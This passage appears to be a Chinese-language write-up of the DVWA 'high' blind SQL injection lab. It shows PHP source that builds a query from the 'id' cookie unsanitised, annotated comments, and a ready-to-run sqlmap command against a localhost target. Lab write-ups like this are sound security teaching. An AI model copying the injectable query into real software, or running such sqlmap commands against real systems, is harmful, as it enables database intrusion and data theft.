        echo '<pre>User ID exists in the database.</pre>';
    }
    else {
        // Might sleep a random amount
        if( rand( 0, 5 ) == 3 ) {
            sleep( rand( 2, 4 ) );
        }

        // User wasn't found, so the page wasn't!
        header( $_SERVER[ 'SERVER_PROTOCOL' ] . ' 404 Not Found' );

        // Feedback for end user
        echo '<pre>User ID is MISSING from the database.</pre>';
    }

    ((is_null($___mysqli_res = mysqli_close($GLOBALS["___mysqli_ston"]))) ? false : $___mysqli_res);
}

?>

<!-- 加入注释 -->

<?php

// 检查是否存在名为 'id' 的 cookie
if( isset( $_COOKIE[ 'id' ] ) ) {
    // 获取 cookie 中的用户 ID
    $id = $_COOKIE[ 'id' ];

    // 构建查询语句，从 'users' 表中获取用户的第一和最后一个名字
    // 注意：直接使用用户输入的数据构建查询语句存在 SQL 注入风险，建议使用预处理语句
    $getid  = "SELECT first_name, last_name FROM users WHERE user_id = '$id' LIMIT 1;";

    // 执行 SQL 查询
    // 移除了 'or die' 以抑制 MySQL 错误，建议在生产环境中使用更健全的错误处理机制
    $result = mysqli_query($GLOBALS["___mysqli_ston"],  $getid );

    // 检查查询结果中的行数
    // 使用 @ 符号抑制错误，建议在开发环境中关闭错误抑制以便于调试
    $num = @mysqli_num_rows( $result );

    if( $num > 0 ) {
        // 输出用户存在的反馈信息
        echo '<pre>用户在数据库中存在。</pre>';
    }
    else {
        // 生成一个随机的睡眠时间（2到4秒），仅在随机数等于3时执行
        // 这可能用于模拟延迟或防止自动化攻击
        if( rand( 0, 5 ) == 3 ) {
            sleep( rand( 2, 4 ) );
        }

        // 发送404 Not Found HTTP响应头
        header( $_SERVER[ 'SERVER_PROTOCOL' ] . ' 404 Not Found' );

        // 输出用户不存在的反馈信息
        echo '<pre>用户在数据库中不存在。</pre>';
    }

    // 关闭数据库连接，并检查关闭是否成功
    ((is_null($___mysqli_res = mysqli_close($GLOBALS["___mysqli_ston"]))) ? false : $___mysqli_res);
}

?>

$id = $_COOKIE[ 'id' ];

$getid  = "SELECT first_name, last_name FROM users WHERE user_id = '$id' LIMIT 1;";

这里是从 Cookie 中获取 id 然后倒入到数据库中查询的，那么知道注入点之后依然可以使用 sqlmap 来进行注入

sqlmap -u "http://127.0.0.1:8888/vulnerabilities/sqli_blind/" --cookie="id=1*; PHPSESSID=ostjqce3ggb6tvlv55sg9hs7vi; security=high" --dbms=MySQL --technique=B --random-agent --flush-session -v 3
```
